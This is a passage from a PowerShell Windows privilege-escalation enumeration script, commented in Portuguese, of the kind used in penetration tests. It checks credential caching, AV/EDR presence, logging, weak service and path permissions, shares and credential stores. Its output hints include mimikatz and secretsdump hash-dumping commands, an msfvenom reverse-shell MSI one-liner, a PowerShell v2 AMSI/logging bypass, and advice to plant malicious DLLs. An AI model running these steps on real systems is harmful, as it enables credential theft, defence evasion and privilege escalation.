    W-Sub "WDigest — senhas em texto claro no LSASS"
    try {
        $wd = (Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest" -Name "UseLogonCredential").UseLogonCredential
        if ($wd -eq 1) { W-Crit "WDigest UseLogonCredential=1 — senhas em TEXTO CLARO no LSASS! (mimikatz sekurlsa::wdigest)" }
        else           { W-Ok "WDigest desabilitado (UseLogonCredential=$wd)" }
    } catch { W-Ok "WDigest: UseLogonCredential nao definido (default=desabilitado em Win8+)" }

    W-Sub "Cached Domain Credentials (DCC2)"
    try {
        $cached = (Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" -Name "CachedLogonsCount").CachedLogonsCount
        if ([int]$cached -gt 0) {
            W-Med "CachedLogonsCount=$cached — $cached hash(es) DCC2 cached em HKLM\SECURITY\Cache (requer SYSTEM)"
            W-Data "Extrair: mimikatz lsadump::cache ou impacket-secretsdump -hashes ... LOCAL"
        } else { W-Ok "CachedLogonsCount=0 — sem hashes em cache" }
    } catch { W-Med "Cached creds: nao foi possivel verificar" }

    W-Sub "AV/EDR instalado"
    try {
        $avs = Get-CimInstance -Namespace "root\SecurityCenter2" -ClassName AntiVirusProduct -ErrorAction Stop
        if ($avs) {
            $avs | ForEach-Object {
                $stateInt    = [int]$_.productState
                $rtByte      = ($stateInt -shr 12) -band 0xF
                $defByte     = ($stateInt -shr 4)  -band 0xF
                $rtActive    = $rtByte -ne 0
                $defUpToDate = $defByte -eq 0
                $rtStr  = if ($rtActive)    { "RealTime:ATIVO"    } else { "RealTime:INATIVO" }
                $defStr = if ($defUpToDate) { "Defs:ATUALIZADO"   } else { "Defs:DESATUALIZADO" }
                $sev    = if (-not $rtActive) { "HIGH" } else { "INFO" }
                if ($sev -eq "HIGH") { W-High "AV: $($_.displayName) | $rtStr | $defStr (state=0x$($stateInt.ToString('X')))" }
                else                 { W-Info  "AV: $($_.displayName) | $rtStr | $defStr" }
            }
        } else { W-Med "Nenhum AV detectado via WMI SecurityCenter2" }
    } catch { W-Info "Erro AV WMI: $_" }

    # Deteccao de EDR por processo e servico
    W-Sub "EDR/EPP — deteccao por processo e servico"
    $edrSignatures = @(
        @{ Name="Windows Defender";      Procs=@("MsMpEng","NisSrv","SecurityHealthService") },
        @{ Name="CrowdStrike Falcon";    Procs=@("CSFalconService","CSFalconContainer","falcon-sensor","csagent") },
        @{ Name="SentinelOne";           Procs=@("SentinelAgent","SentinelServiceHost","sentinelagent") },
        @{ Name="Carbon Black";          Procs=@("cb","cbdefense","CbDefense","CarbonBlack") },
        @{ Name="Cylance";               Procs=@("CylanceSvc","CylanceUI","cylancesvc") },
        @{ Name="Elastic EDR";           Procs=@("elastic-agent","elastic-endpoint") },
        @{ Name="Tanium";                Procs=@("TaniumClient","TaniumCX") },
        @{ Name="Cybereason";            Procs=@("CybereasonAV","minionhost","CrAmTray") },
        @{ Name="Palo Alto Cortex XDR";  Procs=@("cyserver","cytray","CyveraService") },
        @{ Name="Sophos";                Procs=@("SophosAV","SophosUI","swi_service") },
        @{ Name="Symantec/Broadcom SEP"; Procs=@("Smc","ccSvcHst","SmcGui") },
        @{ Name="McAfee/Trellix";        Procs=@("McShield","mfefire","masvc","macmnsvc") },
        @{ Name="Kaspersky";             Procs=@("avp","avpui","klnagent") },
        @{ Name="ESET";                  Procs=@("ekrn","egui","eguiProxy") },
        @{ Name="Trend Micro";           Procs=@("PccNTMon","TmListen","ntrtscan") },
        @{ Name="Bitdefender";           Procs=@("bdagent","vsserv","bdredline") },
        @{ Name="F-Secure/WithSecure";   Procs=@("fsgk32st","fsavgui","WithSecure") },
        @{ Name="Malwarebytes";          Procs=@("MBAMService","mbamgui","MbamPt") }
    )
    $runningProcs = (Get-Process -ErrorAction SilentlyContinue).ProcessName
    $detectedAny  = $false
    foreach ($edr in $edrSignatures) {
        $hit = $edr.Procs | Where-Object { $runningProcs -contains $_ }
        if ($hit) {
            W-Info "EDR detectado: $($edr.Name) [processos: $($hit -join ', ')]"
            $detectedAny = $true
        }
    }
    if (-not $detectedAny) { W-High "Nenhum EDR/AV detectado por processo — ambiente potencialmente desprotegido!" }

    W-Sub "PowerShell — versao, logging e CLM"
    try {
        # PS v2 disponivel = bypass de logging/AMSI
        $ps2 = Get-WindowsOptionalFeature -Online -FeatureName "MicrosoftWindowsPowerShellV2" -ErrorAction SilentlyContinue
        if ($ps2 -and $ps2.State -eq "Enabled") {
            W-High "PowerShell v2 instalado — pode ser usado para bypass de AMSI/ScriptBlock Logging"
            W-Data "powershell -Version 2 -Command <cmd>"
        }
        # Script Block Logging
        $sbl = (Get-ItemProperty "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging" -Name "EnableScriptBlockLogging").EnableScriptBlockLogging
        if ($sbl -eq 1) {
            W-Med "ScriptBlock Logging ativo — comandos PS sendo logados em Event ID 4104"
            W-Med "OPSEC: execucao DESTA ferramenta gravada nos logs (Event ID 4104) — valores sensiveis mascarados na saida"
        } else { W-Ok "ScriptBlock Logging desabilitado" }
        # ETW — Microsoft-Windows-PowerShell provider (captura mesmo sem GPO de ScriptBlock Logging)
        try {
            $etwSessions = logman query -ets 2>&1 | Where-Object { $_ -match "PowerShell|ETWProvider" }
            if ($etwSessions) {
                W-Med "OPSEC: sessao ETW PowerShell ativa — execucao capturada mesmo sem ScriptBlock Logging GPO"
                $etwSessions | ForEach-Object { W-Data $_.Trim() }
            }
        } catch {}
        # AMSI — verificar se provider esta ativo no processo atual
        try {
            $amsiDll = [System.IO.Path]::Combine($env:SystemRoot, "System32", "amsi.dll")
            $amsiLoaded = [System.AppDomain]::CurrentDomain.GetAssemblies() | Where-Object { $_.Location -match "amsi" }
            if ((Test-Path $amsiDll) -and $amsiLoaded) {
                W-Med "OPSEC: AMSI carregado neste processo — scripts em memoria sao inspecionados"
            } elseif (Test-Path $amsiDll) {
                W-Info "AMSI: amsi.dll presente mas nao detectado como carregado neste processo"
            }
        } catch {}
        # Constrained Language Mode
        $clm = $ExecutionContext.SessionState.LanguageMode
        if ($clm -eq "ConstrainedLanguage") { W-Med "ConstrainedLanguage Mode ativo — operacoes PS limitadas" }
        else                                { W-Ok "LanguageMode: $clm" }
    } catch { W-Info "Erro PS settings: $_" }

    W-Sub "Discos e volumes montados"
    try {
        Get-Volume -ErrorAction Stop | Where-Object { $_.DriveLetter } | ForEach-Object {
            $free = [math]::Round($_.SizeRemaining/1GB,1)
            $tot  = [math]::Round($_.Size/1GB,1)
            W-Data "$($_.DriveLetter): | $($_.FileSystemLabel) | $($_.FileSystem) | Livre: ${free}GB / ${tot}GB | $($_.HealthStatus)"
        }
        # Discos removiveis/USB
        Get-CimInstance Win32_DiskDrive | Where-Object { $_.MediaType -match "Removable|External" } |
            ForEach-Object { W-Med "Disco removivel: $($_.Caption) ($([math]::Round($_.Size/1GB,1))GB)" }
    } catch { W-Info "Erro volumes: $_" }

    W-Sub "Tabela ARP — hosts ativos na rede local"
    try {
        $arp = Get-NetNeighbor -ErrorAction Stop | Where-Object { $_.State -ne "Unreachable" -and $_.IPAddress -notmatch "^ff|^224|^::1|^fe80" }
        $arp | ForEach-Object { W-Data "$($_.IPAddress.PadRight(20)) $($_.LinkLayerAddress.PadRight(20)) $($_.State)" }
    } catch { arp -a 2>&1 | ForEach-Object { W-Data $_ } }

    W-Sub "Software instalado (potencialmente vulneravel)"
    # Tabela de versoes conhecidamente vulneraveis: nome (regex) => versao_maxima_vulneravel, CVE/desc
    $vulnSoftware = @(
        @{ Pattern="OpenSSH.*Windows"; MaxVer=[version]"9.5.0.0"; Desc="CVE-2023-48795 (Terrapin) — upgrade para 9.6+" },
        @{ Pattern="PuTTY";            MaxVer=[version]"0.80.0.0"; Desc="CVE-2024-31497 (ECDSA key leak) — upgrade para 0.81+" },
        @{ Pattern="Notepad\+\+";      MaxVer=[version]"8.6.1.0";  Desc="CVE-2023-40031 (buffer overflow) — upgrade para 8.6.2+" },
        @{ Pattern="7-Zip";            MaxVer=[version]"23.1.0.0";  Desc="CVE-2023-31102 (heap overflow) — upgrade para 23.01+" },
        @{ Pattern="WinRAR";           MaxVer=[version]"6.22.0.0";  Desc="CVE-2023-38831 (RCE via archive) — upgrade para 6.23+" },
        @{ Pattern="Git.*Windows";     MaxVer=[version]"2.42.0.0";  Desc="CVE-2023-29007 (config injection) — upgrade para 2.42.0+" }
    )
    try {
        $regPaths = @(
            "HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\*",
            "HKLM:\Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*",
            "HKCU:\Software\Microsoft\Windows\CurrentVersion\Uninstall\*"
        )
        $seen = @{}
        $allSoftware = @()
        foreach ($rp in $regPaths) {
            Get-ItemProperty $rp -ErrorAction SilentlyContinue |
                Where-Object { $_.DisplayName -and -not $seen[$_.DisplayName] } |
                ForEach-Object {
                    $seen[$_.DisplayName] = $true
                    $allSoftware += $_
                    if (-not $Fast) { W-Data "$($_.DisplayName) v$($_.DisplayVersion) [$($_.Publisher)]" }
                }
        }
        # Verificar versoes vulneraveis
        foreach ($vs in $vulnSoftware) {
            $match = $allSoftware | Where-Object { $_.DisplayName -match $vs.Pattern -and $_.DisplayVersion }
            foreach ($m in $match) {
                try {
                    $instVer = [version]($m.DisplayVersion -replace '[^0-9.]','')
                    if ($instVer -le $vs.MaxVer) {
                        W-High "Software vulneravel: $($m.DisplayName) v$($m.DisplayVersion) — $($vs.Desc)"
                    }
                } catch {}
            }
        }
        if ($Fast) { W-Info "Lista completa de software omitida (-Fast ativo) — $($allSoftware.Count) itens encontrados" }
    } catch { W-Info "Erro ao enumerar software: $_" }

    W-Sub "Pastas graváveis em locais sensiveis"
    $sensitivePaths = @(
        "C:\Windows", "C:\Windows\System32", "C:\Windows\SysWOW64",
        "C:\Program Files", "C:\Program Files (x86)",
        "C:\ProgramData", "C:\Temp", "C:\Windows\Temp"
    )
    foreach ($p in $sensitivePaths) {
        if ((Test-Path $p) -and (Find-WritablePath $p)) {
            W-High "Pasta gravavel: $p"
        }
    }
}

# ─── MODULO: REDE ────────────────────────────────────────────────────────────

function Invoke-NetworkChecks {
    W-Sec "REDE — Interfaces, Conexoes e Firewall"

    W-Sub "Interfaces de rede"
    try {
        Get-NetIPAddress -ErrorAction Stop | Where-Object { $_.AddressFamily -eq "IPv4" } |
        ForEach-Object {
            W-Info "$($_.InterfaceAlias.PadRight(25)) $($_.IPAddress.PadRight(18)) /$($_.PrefixLength)"
        }
    } catch {
        ipconfig /all 2>&1 | ForEach-Object { W-Data $_ }
    }

    W-Sub "Rotas"
    try {
        Get-NetRoute -ErrorAction Stop | Where-Object { $_.DestinationPrefix -ne "0.0.0.0/0" -and $_.DestinationPrefix -notmatch "::" } |
        Select-Object -First 20 | ForEach-Object {
            W-Data "$($_.DestinationPrefix.PadRight(22)) via $($_.NextHop.PadRight(18)) [if $($_.InterfaceIndex)]"
        }
    } catch { route print 2>&1 | Select-Object -First 30 | ForEach-Object { W-Data $_ } }

    $netstatOut = netstat -ano 2>&1
    # Mapa PID->nome construido uma vez — evita N chamadas Get-Process (uma por porta)
    $procMap = @{}
    try { Get-Process -ErrorAction Stop | ForEach-Object { $procMap[[string]$_.Id] = $_.ProcessName } } catch {}

    W-Sub "Portas em escuta (LISTENING)"
    try {
        $conns = $netstatOut | Where-Object { $_ -match "LISTENING" }
        $conns | ForEach-Object {
            $parts = $_ -split '\s+' | Where-Object { $_ -ne "" }
            if ($parts.Count -ge 5) {
                $localAddr = $parts[1]
                # Formato: Proto  LocalAddr  ForeignAddr  State  PID
                # $pid colide com a variavel automatica read-only $PID (nomes de variavel
                # no PowerShell sao case-insensitive) — usar $portPid para nao ser ignorado
                $portPid  = $parts[-1]   # PID esta sempre na ultima coluna do netstat
                $procName = if ($procMap.ContainsKey($portPid)) { $procMap[$portPid] } else { "N/A" }
                # Portas internas (127.0.0.1) com nome de processo
                $highlight = $localAddr -match "127\.0\.0\.1"
                if ($highlight) { W-Med "LOCAL  $($localAddr.PadRight(25)) PID $($portPid.PadLeft(6))  $procName" }
                else             { W-Data "       $($localAddr.PadRight(25)) PID $($portPid.PadLeft(6))  $procName" }
            }
        }
    } catch { $netstatOut | ForEach-Object { W-Data $_ } }

    W-Sub "Conexoes estabelecidas"
    try {
        $netstatOut | Where-Object { $_ -match "ESTABLISHED" } | Select-Object -First 20 |
        ForEach-Object { W-Data $_ }
    } catch {}

    W-Sub "Hosts file"
    try {
        $hostsLines = Get-Content "C:\Windows\System32\drivers\etc\hosts" -ErrorAction Stop | Where-Object { $_ -notmatch "^#" -and $_ -match "\S" }
        $hostsLines | ForEach-Object { W-Data $_ }
        $suspicious = $hostsLines | Where-Object { $_ -match "google|microsoft|windows|defender|update" }
        if ($suspicious) {
            W-High "Entradas suspeitas no hosts file (possivel malware/AV bypass):"
            $suspicious | ForEach-Object { W-Data $_ }
        }
    } catch { W-Info "Erro hosts file: $_" }

    W-Sub "DNS Cache"
    try {
        $dns = Get-DnsClientCache -ErrorAction Stop | Select-Object -First 30
        $dns | ForEach-Object { W-Data "$($_.Entry) -> $($_.Data)" }
    } catch { ipconfig /displaydns 2>&1 | Select-Object -First 40 | ForEach-Object { W-Data $_ } }

    W-Sub "Compartilhamentos (Shares)"
    try {
        Get-SmbShare -ErrorAction Stop | ForEach-Object {
            W-Info "Share: $($_.Name.PadRight(20)) Path: $($_.Path)"
            if ($_.Path -and (Find-WritablePath $_.Path)) {
                W-High "  -> Share com pasta gravavel: $($_.Path)"
            }
        }
    } catch { net share 2>&1 | ForEach-Object { W-Data $_ } }

    W-Sub "Regras de firewall desabilitadas ou permissivas"
    try {
        $rules = Get-NetFirewallRule -ErrorAction Stop | Where-Object {
            $_.Enabled -eq "True" -and $_.Action -eq "Allow" -and $_.Direction -eq "Inbound"
        }
        $broad = $rules | Where-Object { $_.LocalPort -match "Any|0" -or $_.RemoteAddress -match "Any" }
        if ($broad) {
            W-Med "$($broad.Count) regra(s) de firewall permissiva(s) (Allow Inbound Any):"
            $broad | Select-Object -First 10 | ForEach-Object { W-Data "$($_.DisplayName)" }
        } else {
            W-Ok "Sem regras de firewall excessivamente permissivas detectadas"
        }
    } catch { W-Info "Erro firewall: $_" }

    W-Sub "LLMNR / NBT-NS / mDNS — vetores de relay NTLM"
    try {
        # LLMNR: desabilitado via GPO quando EnableMulticast=0
        $llmnr = (Get-ItemProperty "HKLM:\SOFTWARE\Policies\Microsoft\Windows NT\DNSClient" -Name "EnableMulticast" -ErrorAction Stop).EnableMulticast
        if ($llmnr -eq 0) { W-Ok "LLMNR desabilitado (EnableMulticast=0)" }
        else               { W-High "LLMNR ATIVO — Responder captura hashes NTLM na rede local" }
    } catch { W-High "LLMNR: politica nao definida (habilitado por default) — Responder captura hashes NTLM na rede local" }

    try {
        # NBT-NS: NodeType 2=P-node(sem broadcast), 8=H-node — valores diferentes de 2 mantem NBT-NS ativo
        $nbt = (Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Services\NetBT\Parameters" -Name "NodeType" -ErrorAction Stop).NodeType
        if ($nbt -eq 2) { W-Ok "NBT-NS desabilitado (NodeType=P-node)" }
        else             { W-High "NBT-NS ATIVO (NodeType=$nbt) — Responder captura hashes NTLM" }
    } catch { W-High "NBT-NS: NodeType nao definido (habilitado por default) — Responder captura hashes NTLM" }

    try {
        # mDNS: desabilitado via EnableMDNS=0 (Windows 10 1709+)
        $mdns = (Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Services\Dnscache\Parameters" -Name "EnableMDNS" -ErrorAction Stop).EnableMDNS
        if ($mdns -eq 0) { W-Ok "mDNS desabilitado" }
        else               { W-Med "mDNS ATIVO — possivel vetor de envenenamento de resolucao local" }
    } catch { W-Med "mDNS: nao definido (habilitado por default em Win10 1709+)" }

    W-Sub "Adaptadores wireless — perfis salvos (senhas)"
    Invoke-WiFiScan
}

# ─── MODULO: SERVICOS ────────────────────────────────────────────────────────

function Invoke-ServicesChecks {
    W-Sec "SERVICOS, TASKS E BINARIOS"

    $allSvcs = @()
    try { $allSvcs = @(Get-CimInstance Win32_Service -ErrorAction Stop) }
    catch { W-Info "Win32_Service WMI inacessivel — checks de servicos ignorados: $_"; return }

    # ── Loop unico sobre $allSvcs: Unquoted + Binario gravavel + UNC (evita 3 passagens)
    W-Sub "Servicos — Unquoted Path / Binario gravavel / UNC"
    try {
        $foundUnquoted = $false; $foundWritable = $false; $foundUNC = $false
        $trustees = "(WD|BU|IU|AU|LW|S-1-1-0|S-1-5-11|S-1-5-32-545)"
        $allSvcs | Where-Object { $_.PathName } | ForEach-Object {
            $svc = $_; $p = $svc.PathName
            # UNC
            if ($p -match "^\\\\") {
                W-High "Servico com path UNC: '$($svc.Name)' -> $p"
                $foundUNC = $true
            }
            # Extrair exe preservando espacos
            $exe = if ($p -match '^"([^"]+)"') { $Matches[1] } else { ($p -split '\s+')[0] }
            # Binario gravavel
            if ($exe -and (Test-Path $exe) -and $exe -notmatch 'system32|SysWOW64|WinSxS') {
                if (Find-WritablePath $exe) {
                    $sev = if ($svc.StartMode -eq "Auto" -and $svc.State -eq "Running") { "CRIT" } else { "HIGH" }
                    if ($sev -eq "CRIT") { W-Crit "Servico com binario gravavel: '$($svc.Name)' -> $exe" }
                    else                 { W-High  "Servico com binario gravavel: '$($svc.Name)' -> $exe" }
                    $foundWritable = $true
                }
            }
            # Unquoted Service Path
            if ($p -notmatch '^"' -and $p -match ' ' -and $p -match '\.exe' -and $p -notmatch 'system32|SysWOW64') {
                W-High "Unquoted: '$($svc.Name)' (State: $($svc.State)) -> $p"
                $cleanPath = if ($p -match '\.exe') { ($p -split '(?i)\.exe')[0] + '.exe' } else { ($p -split '\s+')[0] }
                $cur = ""
                foreach ($part in $cleanPath.Split('\')) {
                    if ($cur -ne "") { $cur += "\" }
                    $cur += $part
                    if ($cur -match ' ' -and (Test-Path $cur) -and (Find-WritablePath $cur)) {
                        W-Crit "  -> Componente gravavel: $cur"
                    }
                }
                $foundUnquoted = $true
            }
        }
        if (-not $foundUnquoted)  { W-Ok "Nenhum Unquoted Service Path fora do System32" }
        if (-not $foundWritable)  { W-Ok "Nenhum servico com binario gravavel" }
        if (-not $foundUNC)       { W-Ok "Nenhum servico com path UNC" }
    } catch { W-Info "Erro checks servicos: $_" }

    W-Sub "Servicos — permissao fraca na SCM (sc sdshow) e reconfigurar (sc config)"
    try {
        $foundSddl = $false
        $foundCfg  = $false
        $allSvcs | Where-Object { $_.StartMode -eq "Auto" -and $_.State -eq "Running" } |
        Select-Object -First 50 | ForEach-Object {
            $svc  = $_
            $sddl = sc.exe sdshow $svc.Name 2>&1
            if ($sddl -match "\(A;;[A-Z]*GA[A-Z]*;;;$trustees\)" -or
                $sddl -match "\(A;;[A-Z]*GW[A-Z]*;;;$trustees\)" -or
                $sddl -match "\(A;;[A-Z]*RP[A-Z]*WP[A-Z]*;;;$trustees\)" -or
                $sddl -match "\(A;;[A-Z]*WP[A-Z]*RP[A-Z]*;;;$trustees\)") {
                W-High "Servico '$($svc.Name)' com SDDL permissivo para users comuns"
                $foundSddl = $true
            }
            if ($sddl -match "\(A;;[A-Z]*(CC|GA)[A-Z]*;;;(WD|BU|IU|AU|S-1-1-0|S-1-5-11|S-1-5-32-545)\)") {
                W-Crit "Servico '$($svc.Name)' — user comum pode reconfigurar (sc config) = privesc"
                $foundCfg = $true
            }
        }
        if (-not $foundSddl) { W-Ok "Nenhuma permissao SCM perigosa detectada (Auto+Running, amostra 50)" }
        if (-not $foundCfg)  { W-Ok "Nenhum servico Auto+Running reconfiguravel por user comum" }
    } catch { W-Info "Erro SCM SDDL: $_" }

    W-Sub "Scheduled Tasks — binarios graváveis e autores suspeitos"
    try {
        $found = $false
        Get-ScheduledTask | Where-Object { $_.State -ne "Disabled" } | ForEach-Object {
            $task = $_
            $task.Actions | Where-Object { $_.CimClass -and $_.CimClass.CimClassName -eq "MSFT_TaskExecAction" } | ForEach-Object {
                $exe = ($_.Execute -replace '"','').Trim()
                if ($exe -and (Test-Path $exe) -and $exe -notmatch 'system32|SysWOW64') {
                    if (Find-WritablePath $exe) {
                        $lvl = $task.Principal.RunLevel
                        $sev = if ($lvl -eq "Highest") { "CRIT" } else { "HIGH" }
                        $msg = "Task '$($task.TaskName)' binario gravavel: $exe (RunLevel: $lvl)"
                        if ($sev -eq "CRIT") { W-Crit $msg } else { W-High $msg }
                        $found = $true
                    }
                }
            }
        }
        if (-not $found) { W-Ok "Nenhuma Scheduled Task com binario gravavel" }
    } catch { W-Info "Erro tasks: $_" }

    W-Sub "DLL Search Order Hijacking — diretorios graváveis no PATH"
    try {
        $pathDirs = $env:PATH -split ";"
        foreach ($dir in $pathDirs) {
            if (-not $dir) { continue }
            if (-not (Test-Path $dir -ErrorAction SilentlyContinue)) {
                W-High "Diretorio PATH inexistente (phantom hijack): $dir — crie-o e plante DLL maliciosa"
            } elseif (Find-WritablePath $dir) {
                W-High "Diretorio PATH gravavel (DLL hijacking): $dir"
            }
        }
    } catch { W-Info "Erro PATH DLL: $_" }

    W-Sub "AlwaysInstallElevated"
    try { $hklm = (Get-ItemProperty "HKLM:\SOFTWARE\Policies\Microsoft\Windows\Installer" -Name AlwaysInstallElevated -ErrorAction Stop).AlwaysInstallElevated } catch { $hklm = 0 }
    try { $hkcu = (Get-ItemProperty "HKCU:\SOFTWARE\Policies\Microsoft\Windows\Installer" -Name AlwaysInstallElevated -ErrorAction Stop).AlwaysInstallElevated } catch { $hkcu = 0 }
    if ($hklm -eq 1 -and $hkcu -eq 1) {
        W-Crit "AlwaysInstallElevated ATIVO — qualquer MSI roda como SYSTEM!"
        W-Data "msfvenom -p windows/x64/shell_reverse_tcp LHOST=X LPORT=Y -f msi > s.msi ; msiexec /quiet /i s.msi"
    } elseif ($hklm -eq 1 -or $hkcu -eq 1) {
        W-Med "AlwaysInstallElevated parcial (HKLM=$hklm HKCU=$hkcu) — ambos precisam ser 1 para explorar"
    } else { W-Ok "AlwaysInstallElevated nao configurado" }

    W-Sub "MSI Transforms — pasta de cache gravavel"
    if (Find-WritablePath "C:\Windows\Installer") {
        W-High "C:\Windows\Installer gravavel — possivel MSI transform injection"
    }

    W-Sub "Print Nightmare — Spooler e permissoes"
    try {
        $spooler = Get-Service -Name Spooler -ErrorAction Stop
        if ($spooler.Status -eq "Running") {
            W-Med "Spooler ativo"
            if (Find-WritablePath "C:\Windows\System32\spool\drivers") {
                W-Crit "Print Nightmare: pasta de drivers gravavel! CVE-2021-1675 / CVE-2021-34527"
            }
        } else { W-Ok "Spooler desativado" }
    } catch { W-Ok "Spooler: servico nao encontrado ou inacessivel" }

    W-Sub "LOLBAS — binarios OS em caminhos graváveis"
    $lolbas = @("mshta.exe","wscript.exe","cscript.exe","rundll32.exe","regsvr32.exe",
                 "certutil.exe","bitsadmin.exe","msiexec.exe","installutil.exe",
                 "regasm.exe","regsvcs.exe","msbuild.exe","cmstp.exe","ieexec.exe")
    $found = $false
    foreach ($bin in $lolbas) {
        $paths = @("C:\Windows\System32\$bin","C:\Windows\SysWOW64\$bin") | Where-Object { Test-Path $_ }
        foreach ($p in $paths) {
            if (Find-WritablePath $p) {
                W-Crit "LOLBAS gravavel: $p — substituir para RCE sem AV"
                $found = $true
            }
        }
    }
    if (-not $found) { W-Ok "LOLBAS: sem binarios graváveis em System32/SysWOW64" }

    W-Sub "Registry AutoRun HKCU — graváveis por usuario atual"
    $hkcuRuns = @(
        "HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
        "HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce",
        "HKCU:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
    )
    foreach ($k in $hkcuRuns) {
        try {
            $vals = Get-ItemProperty $k -ErrorAction Stop
            $vals.PSObject.Properties | Where-Object { $_.Name -notmatch "^PS" } | ForEach-Object {
                $v = $_.Value
                $exe = if ($v -match '^"([^"]+)"') { $Matches[1] } else { ($v -split '\s+')[0] }
                W-High "HKCU AutoRun (gravavel por user): $($_.Name) -> $v"
                if ($exe -and (Test-Path $exe) -and (Find-WritablePath $exe)) {
                    W-Crit "  -> Binario do AutoRun gravavel: $exe"
                }
            }
        } catch {}
    }

    W-Sub "Compartilhamentos — acesso anonimo e Everyone"
    try {
        $shares = Get-CimInstance Win32_Share | Where-Object { $_.Name -notmatch 'ADMIN\$|IPC\$|C\$|[A-Z]\$' }
        foreach ($sh in $shares) {
            W-Info "Share: $($sh.Name) -> $($sh.Path)"
            try {
                $sd  = Get-CimInstance Win32_LogicalShareSecuritySetting -Filter "Name='$($sh.Name)'" -ErrorAction Stop
                $sec = $sd.GetSecurityDescriptor().Descriptor.DACL
                $sec | ForEach-Object {
                    if ($_.Trustee.Name -match "Everyone|Todos|Authenticated Users|NETWORK" -and $_.AccessMask -ge 1179817) {
                        W-High "Share '$($sh.Name)' acessivel por '$($_.Trustee.Name)' (mask=$($_.AccessMask))"
                    }
                    if ($_.Trustee.SIDString -eq "S-1-1-0" -or $_.Trustee.SIDString -eq "S-1-5-7") {
                        W-Crit "Share '$($sh.Name)' aberto para Everyone/Anonymous!"
                    }
                }
            } catch {}
        }
    } catch { W-Info "Erro shares: $_" }

    W-Sub "PowerShell JEA Endpoints"
    try {
        $eps = Get-PSSessionConfiguration -ErrorAction Stop | Where-Object { $_.Name -ne "microsoft.powershell" -and $_.Name -ne "microsoft.powershell32" }
        if ($eps) {
            foreach ($ep in $eps) {
                W-Med "JEA Endpoint: '$($ep.Name)' | RunAs: $($ep.RunAsUser) | SDDL: $($ep.SecurityDescriptorSddl)"
                if ($ep.SecurityDescriptorSddl -match "S-1-1-0|WD|BU") {
                    W-High "JEA '$($ep.Name)' acessivel por todos — verificar allowlist de comandos"
                }
            }
        } else { W-Ok "Nenhum JEA endpoint customizado" }
    } catch { W-Info "JEA: $_ (requer admin)" }

    W-Sub "Bitlocker — volumes sem criptografia"
    try {
        $vols = Get-CimInstance -Namespace "root\cimv2\security\MicrosoftVolumeEncryption" `
                                -ClassName Win32_EncryptableVolume -ErrorAction Stop
        foreach ($v in $vols) {
            # ProtectionStatus: 0=Off 1=On 2=Unknown
            if ($v.ProtectionStatus -eq 0) {
                W-High "Bitlocker OFF em $($v.DriveLetter) — acesso offline ao SAM/NTDS possivel"
            } else {
                W-Ok "Bitlocker ativo em $($v.DriveLetter)"
            }
        }
    } catch { W-Info "Bitlocker: nao disponivel ou requer admin" }

    W-Sub "Windows Error Reporting — dumps de processos"
    try {
        $werDir = "$env:LOCALAPPDATA\Microsoft\Windows\WER\ReportArchive"
        if (Test-Path $werDir) {
            $dumps = Get-ChildItem $werDir -Recurse -Filter "*.dmp" -ErrorAction SilentlyContinue
            if ($dumps.Count -gt 0) {
                W-High "WER: $($dumps.Count) dump(s) em $werDir — podem conter credenciais/tokens"
                $dumps | Select-Object -First 5 | ForEach-Object { W-Data $_.FullName }
            }
        }
        $wldpDir = "C:\Windows\System32\WerFault.exe"
        if (Test-Path $wldpDir) {
            $reg = (Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows\Windows Error Reporting" -ErrorAction SilentlyContinue)
            if ($reg -and $reg.DontShowUI -eq 1) { W-Med "WER silencioso ativo (DontShowUI=1)" }
        }
    } catch {}

    W-Sub "Scheduled Tasks — credenciais RunAs expostas"
    try {
        $found = $false
        schtasks /query /fo CSV /v 2>&1 | ConvertFrom-Csv -ErrorAction SilentlyContinue |
        Where-Object { $_."Run As User" -and $_."Run As User" -notmatch "SYSTEM|NETWORK SERVICE|LOCAL SERVICE|N/A" } |
        Select-Object -First 20 | ForEach-Object {
            W-Med "Task '$($_."Task To Run")' roda como '$($_."Run As User")'"
            $found = $true
        }
        if (-not $found) { W-Ok "Nenhuma task com RunAs usuario customizado" }
    } catch {}
}

# ─── MODULO: CREDENCIAIS ────────────────────────────────────────────────────

function Invoke-CredsChecks {
    W-Sec "CREDENCIAIS & SECRETS"

    W-Sub "PowerShell History — todos os perfis"
    Get-UserProfiles | ForEach-Object {
        $hist = "$($_.FullName)\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"
        if (Test-Path $hist) {
            $lines = Get-Content $hist -ErrorAction SilentlyContinue
            if ($null -eq $lines) { return }
            $hits  = $lines | Where-Object { $_ -match "password|passwd|pwd|secret|token|key|credential|iex|downloadstring|webclient|bypass|encode|net use|runas" }
            if ($hits) {
                W-High "PS History hits em $($_.Name):"
                $hits | Select-Object -First 8 | ForEach-Object { W-Data $_ }
            } else { W-Ok "$($_.Name): $($lines.Count) linhas, sem hits" }
        }
    }

    W-Sub "Windows Credential Manager"
    try {
        $cmdkeyJob = Start-Job { cmdkey /list 2>&1 }
        $cmdkeyOut = $cmdkeyJob | Wait-Job -Timeout 8 | Receive-Job -ErrorAction SilentlyContinue
        Remove-Job $cmdkeyJob -Force
        $cmdkeyOut | Where-Object { $_ -match "Target|User|Type" -and $_ -notmatch "Currently" } |
        ForEach-Object { W-High $_ }
    } catch {}

    W-Sub "Credenciais salvas — DPAPI Vault"
    try {
        $vaults = Get-ChildItem "$env:LOCALAPPDATA\Microsoft\Vault" -Directory
        $vaults | ForEach-Object {
            W-High "Vault encontrado: $($_.FullName) — use mimikatz vault::list"
        }
    } catch {}

    W-Sub "DPAPI masterkeys (outros perfis)"
    Get-UserProfiles | ForEach-Object {
        $dp = "$($_.FullName)\AppData\Roaming\Microsoft\Protect"
        if (Test-Path $dp) {
            $keys = @(Get-ChildItem $dp -Recurse -ErrorAction SilentlyContinue)
            if ($keys.Count -gt 0) {
